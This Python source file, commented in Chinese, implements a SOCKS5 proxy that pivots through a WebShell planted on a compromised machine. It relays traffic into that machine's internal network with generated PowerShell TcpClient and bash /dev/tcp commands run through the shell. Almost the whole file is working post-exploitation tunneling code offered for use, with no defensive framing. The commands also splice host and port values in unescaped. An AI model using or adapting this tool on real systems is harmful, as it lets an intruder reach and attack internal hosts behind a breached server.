"""socks5.py - 本地 SOCKS5 代理服务器（经 WebShell 转发）

实现一个 RFC 1928 SOCKS5 服务器，把客户端的 CONNECT 请求
通过 WebShell 在目标机上建立到内网主机的 TCP 连接。

数据流：
  本地客户端 -> SOCKS5 server（本机） -> WebShell（目标机） -> 内网目标

目标机侧通过 PowerShell 建立 TCP socket，用 base64 双向中转数据，
管理端通过 HTTP 轮询/命令执行完成双向字节搬运。
"""
from __future__ import annotations

import base64
import select
import socket
import struct
import threading
from typing import Dict, Optional, Tuple

from .connector import ShellConnector

SOCKS_VERSION = 0x05
NO_AUTH = 0x00
CONNECT = 0x01

# 目标机侧的 PowerShell TCP 转发脚本模板
PS_RELAY = """
$c = New-Object Net.Sockets.TcpClient('{host}', {port});
$s = $c.GetStream();
[Console]::OutputEncoding = [Text.Encoding]::UTF8;
# 读入 base64 数据 -> 发送给内网目标 -> 回读 -> base64 输出
while($true) {{
  $line = [Console]::In.ReadLine();
  if($line -eq $null -or $line -eq '') {{ break }};
  $data = [Convert]::FromBase64String($line);
  $s.Write($data, 0, $data.Length);
  $s.Flush();
  Start-Sleep -Milliseconds 50;
  if($s.DataAvailable) {{
    $buf = New-Object byte[] 65536;
    $n = $s.Read($buf, 0, $buf.Length);
    $out = [Convert]::ToBase64String($buf, 0, $n);
    [Console]::Out.WriteLine($out);
  }} else {{
    [Console]::Out.WriteLine('');
  }}
}}
$c.Close();
"""


class Socks5Server:
    """本地 SOCKS5 代理服务器，请求经 WebShell 转发到内网。"""

    def __init__(self, shell: ShellConnector, bind_host: str = "127.0.0.1", bind_port: int = 1080):
        self.shell = shell
        self.bind_host = bind_host
        self.bind_port = bind_port
        self._running = False
        self._server: Optional[socket.socket] = None
        self._thread: Optional[threading.Thread] = None

    # ---- SOCKS5 协议处理 ----
    def _handshake(self, conn: socket.socket) -> bool:
        """处理 SOCKS5 握手（无认证）。"""
        data = conn.recv(2)
        if len(data) < 2 or data[0] != SOCKS_VERSION:
            return False
        nmethods = data[1]
        methods = conn.recv(nmethods)
        # 回复无认证
        conn.sendall(bytes([SOCKS_VERSION, NO_AUTH]))
        return True

    def _parse_connect(self, conn: socket.socket) -> Optional[Tuple[str, int]]:
        """解析 CONNECT 请求，返回 (host, port)。"""
        data = conn.recv(4)
        if len(data) < 4:
            return None
        ver, cmd, rsv, atyp = data
        if ver != SOCKS_VERSION or cmd != CONNECT:
            return None

        if atyp == 0x01:  # IPv4
            addr = socket.inet_ntoa(conn.recv(4))
        elif atyp == 0x03:  # 域名
            length = conn.recv(1)[0]
            addr = conn.recv(length).decode()
        elif atyp == 0x04:  # IPv6
            addr = socket.inet_ntop(socket.AF_INET6, conn.recv(16))
        else:
            return None

        port = struct.unpack(">H", conn.recv(2))[0]
        return addr, port

    def _reply(self, conn: socket.socket, code: int = 0x00) -> None:
        """发送 SOCKS5 回复。"""
        reply = bytes([SOCKS_VERSION, code, 0x00, 0x01]) + b"\x00\x00\x00\x00" + struct.pack(">H", 0)
        conn.sendall(reply)

    # ---- 目标机侧 TCP 中转 ----
    def _relay_powershell(self, host: str, port: int, data_b64: str) -> str:
        """通过 WebShell 执行一次 PowerShell 数据中转，返回 base64 输出。"""
        # 构建完整 PowerShell：建连接 + 收发一次
        ps = (
            f'$c=New-Object Net.Sockets.TcpClient(\'{host}\',{port});'
            f'$s=$c.GetStream();'
            f'$d=[Convert]::FromBase64String(\'{data_b64}\');'
            f'$s.Write($d,0,$d.Length);$s.Flush();'
            f'Start-Sleep -Milliseconds 100;'
            f'$buf=New-Object byte[] 65536;'
            f'$n=$s.Read($buf,0,$buf.Length);'
            f'[Convert]::ToBase64String($buf,0,$n);$c.Close()'
        )
        return self.shell.command(ps)

    def _relay_bash(self, host: str, port: int, data_b64: str) -> str:
        """通过 WebShell 执行 bash /dev/tcp 中转（Linux 目标机）。"""
        cmd = (
            f"exec 3<>/dev/tcp/{host}/{port}; "
            f"echo {data_b64} | base64 -d >&3; "
            f"sleep 0.1; head -c 65536 <&3 | base64 -w0; exec 3<&-"
        )
        return self.shell.command(cmd)

    def relay(self, host: str, port: int, data: bytes) -> bytes:
        """把数据经 WebShell 转发到内网目标，返回目标响应字节。"""
        data_b64 = base64.b64encode(data).decode()
        # 优先 PowerShell（Windows 目标），回退 bash
        out = self._relay_powershell(host, port, data_b64)
        # 提取 base64 部分（去除可能的提示符/换行）
        import re
        m = re.search(r'[A-Za-z0-9+/=]{4,}', out)
        if not m:
            # 尝试 bash
            out2 = self._relay_bash(host, port, data_b64)
            m = re.search(r'[A-Za-z0-9+/=]{4,}', out2)
            if not m:
                return b""
        try:
            return base64.b64decode(m.group(0))
        except Exception:  # noqa: BLE001
            return b""

    # ---- 客户端会话处理 ----
    def _handle_client(self, conn: socket.socket, addr) -> None:
        try:
            if not self._handshake(conn):
                conn.close()
                return
            target = self._parse_connect(conn)
            if not target:
                self._reply(conn, 0x08)  # 地址类型不支持
                conn.close()
                return
            host, port = target
            self._reply(conn, 0x00)  # 成功

            # 双向数据中转
            while self._running:
                ready, _, _ = select.select([conn], [], [], 1.0)
                if not ready:
                    continue
                try:
                    data = conn.recv(4096)
                except OSError:
                    break
                if not data:
                    break
                resp = self.relay(host, port, data)
                if resp:
                    conn.sendall(resp)
        except Exception:  # noqa: BLE001
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    # ---- 服务器生命周期 ----
    def start(self) -> None:
        """启动 SOCKS5 服务器（后台线程）。"""
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server.bind((self.bind_host, self.bind_port))
        self._server.listen(50)
        self._running = True

        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()
        print(f"[+] SOCKS5 代理已启动: {self.bind_host}:{self.bind_port}")

    def _serve(self) -> None:
        while self._running:
            try:
                conn, addr = self._server.accept()
            except OSError:
                break
            t = threading.Thread(target=self._handle_client, args=(conn, addr), daemon=True)
            t.start()

    def stop(self) -> None:
        """停止 SOCKS5 服务器。"""
        self._running = False
        if self._server:
            try:
                self._server.close()
            except OSError:
                pass
        print("[*] SOCKS5 代理已停止")
